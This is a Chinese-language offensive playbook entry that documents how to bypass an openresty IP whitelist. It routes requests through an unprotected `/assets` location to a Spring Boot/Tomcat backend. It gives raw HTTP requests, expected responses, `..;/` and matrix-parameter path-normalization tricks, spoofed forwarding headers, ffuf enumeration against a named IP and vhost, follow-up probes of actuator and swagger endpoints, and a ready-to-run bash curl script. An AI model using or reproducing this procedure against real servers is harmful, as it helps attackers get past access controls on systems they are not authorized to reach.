## 一句话
前置 openresty 的 IP 白名单只挂在 `location /` 上；`location /assets` 是另一条反代位置且**未做白名单判断** ⇒ 任意出口 IP 都能借 `/assets` 前缀打到其后的 Spring Boot / Tomcat。白名单基于 `remote_addr`，XFF/X-Real-IP/CF-Connecting-IP/Forwarded/Host 一律不能绕。

## 前置条件
- 无需任何凭据，不需要登录态。
- 出口 IP **不在**白名单内（正常情况默认如此，同时也是对照的必需条件）。
- 目标形如 `<面板域名>/` 被 403 挡住，但存在一条静态/资源类豁免前缀（本例 `/assets`，其余常见：`/static`、`/public`、`/favicon.ico`、`/uploads`）。

## 复现（同一出口、同一时刻，只改路径）

### 1) 基线：确认白名单真的生效（阴性对照，必做）
```
GET / HTTP/1.1
Host: <面板域名>
User-Agent: Mozilla/5.0
```
期望：
```
HTTP/1.1 403 Forbidden
(31 字节) Forbidden: IP not in whitelist
```
若这里就是 200 ⇒ 目标没有 IP 白名单，本条不适用，直接打业务。

### 2) 绕过：走豁免前缀
```
GET /assets/ HTTP/1.1
Host: <面板域名>
User-Agent: Mozilla/5.0
```
期望（404 是**后端**给的，不是 openresty 的拦截页）：
```
HTTP/1.1 404
{"timestamp":"...","status":404,"error":"Not Found","path":"/assets/"}
X-Frame-Options: DENY
X-Content-Type-Options: nosniff
Vary: origin,access-control-request-method,access-control-request-headers
```
- `timestamp/status/error/path` 的 JSON 结构 + Spring 安全头 ⇒ 已穿过白名单落到 Spring Boot。
- openresty 自己的 403 是纯文本 31B，与这里的 JSON 404 字节形态完全不同，别混。

### 3) 后端指纹与路径归一化（可选，放大证明力）
```
GET /assets/..;/api/ HTTP/1.1
Host: <面板域名>
Accept: text/html
```
期望：`HTTP/1.1 500` + Spring Boot Whitelabel Error Page（Tomcat 风格，"This application has no explicit mapping for /error"）。
- 带 `;` 的路径在本目标稳定 500，可作为「确定落到 Tomcat 而非 openresty」的硬指纹，也说明后面可以试 `/assets/..;/<context>` 做跨 context 探测。

## 判据
三包同时满足才算成立：
1. `/` → 403 + `Forbidden: IP not in whitelist`（同一 IP、同一时刻）；
2. `/assets/` → 404 且 body 为 Spring JSON、带 Spring 安全头；
3. `/assets/..;/api/` → 500 Whitelabel。
只有第 2 包 404 而第 1 包也是 404 ⇒ openresty 自己 404，没穿过去。

## 已证否：不要在这上面耗时间
同一出口逐个替换以下头打 `/`，**全部仍 403/31B**：
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
CF-Connecting-IP: 1.1.1.1
Forwarded: for=1.1.1.1
```
Host 改成内网名/IP 也无效 —— 白名单看 `$remote_addr`，未启用 realip 模块取头。
（可后续再验的少量变体：`X-Forwarded-For` 双写/多值、`True-Client-IP`、`X-Originating-IP`，但同族目标成功率低。）

## 绕过之后仍然打空的常见原因
- `/assets` 下只有静态资源目录，业务 API 在 `/api` 而 openresty 只把它整条前缀交给后端精确匹配：本例 dir-common 10769 条路径**全部 404**，一条业务路由都没命中。
- 因此拿到 404 JSON 只代表「后端可达」，不代表「有可用接口」。下一步顺序：
  1) 从前端 bundle / 登录页 JS 提取真实 API 路径，逐条套 `/assets` 前缀；
  2) 试 `/assets/..;/<context>/...` 做路径归一跳 context（配合「nginx-tomcat `..` 归一化差异穿 location 白名单」条目的写法）；
  3) 打 Spring 组件面：`/assets/..;/actuator`、`/assets/..;/v3/api-docs`、`/assets/..;/swagger-ui/`；
  4) 组件面全否时，改去其它豁免前缀（`/static`、`/public`）而不是继续堆头。

## 补充验证（2026-11-03 17:54–18:13 UTC，等同 finding #42）
把豁免面边界钉死，防止复用者误判为「16.162.12.253 通用 bypass」：

1. **豁免面穷举**：顶层 `ffuf -u https://<host>/FUZZ -w dir-common-10769.txt` → 10212 条响应中仅 12 条非 403，**全部为 `/assets*`**；`/api`、`/admin`、`/static`、`/favicon.ico` 恒 403。
2. **大小写敏感**：`/ASSETS/`、`/Assets/` → 403；`/assets/../` 被 nginx 归一化回 `/` → 403。
3. **更省事的后端指纹**（比 `..;/` 更短）：
   - `/assets/a;b` → 500 Whitelabel（Spring Security `StrictHttpFirewall` 拒矩阵参数）；
   - `/assets/a%2Fb` → 400 内嵌 Tomcat `HTTP Status 400 – Bad Request`（`Content-Length: 435`、`Content-Language: en`、`text/html;charset=utf-8`）。
4. **前缀下几乎无文件**：`/assets/FUZZ` 用同一字典 10212 条**全部 404**，无 `index.html`、manifest、`actuator`、`swagger`。
5. **旁站对照**：同 IP 的 `szy.duanku.one` 的 `/assets/` 仍是 403/159B(HTML) ⇒ 缺陷是该 vhost 的 location 配置问题，**不是同 IP 通用**；换目标要逐 vhost 重验，别照搬。
6. **端口面**：16.162.12.253 仅 443 开放，80/8080/8443/22/3306/6379/8888 在 VPS 上测均 closed/filtered，别指望绕开反代直连后端端口。

## 失败时的常见原因（补充判读）
- `/assets` 返 403 且 31B 文本 ⇒ 不是这个 vhost，或该 location 已被修；先比 body 的字节数与 `Content-Type`。
- `/assets` 返 404 但 body 是 nginx/openresty 的 HTML ⇒ 没穿到后端，该前缀只是普通静态目录。
- `/assets` 直接 200 且有大 HTML ⇒ 静态首页在，优先扒首页与 JS bundle 而不是继续 fuzz。
- 结果随出口变化 / 对照组失效 ⇒ 本机 HTTP 代理没加 `--noproxy '*'`。

## curl 注意事项
- 有本机 HTTP 代理必须 `--noproxy '*'`，否则会走错出口、对照组失效。
- `..;/`、`%2F` 要原样发出：`..;/` 必须配 `--path-as-is`，否则 curl 自己归一化掉分号段。

## 脚本
```bash
#!/usr/bin/env bash
H="$1"; [ -z "$H" ] && { echo "usage: $0 <host>"; exit 1; }
c(){ curl -sk --noproxy '*' --path-as-is -m 15 -o /tmp/b.$$ -D /tmp/h.$$ "$@" >/dev/null; \
     printf '%-24s %s  %s bytes\n' "$2" "$(head -1 /tmp/h.$$ | tr -d '\r')" "$(wc -c < /tmp/b.$$)"; \
     head -c 300 /tmp/b.$$; echo; echo ---; }
c "https://$H/"                                   "/"
c "https://$H/assets/"                             "/assets/"
c -H 'Accept: text/html' "https://$H/assets/..;/api/" "/assets/..;/api/"
rm -f /tmp/b.$$ /tmp/h.$$
```
判读：第 1 行 403/31B + 第 2 行 404 JSON + 第 3 行 500 Whitelabel = 绕过成立。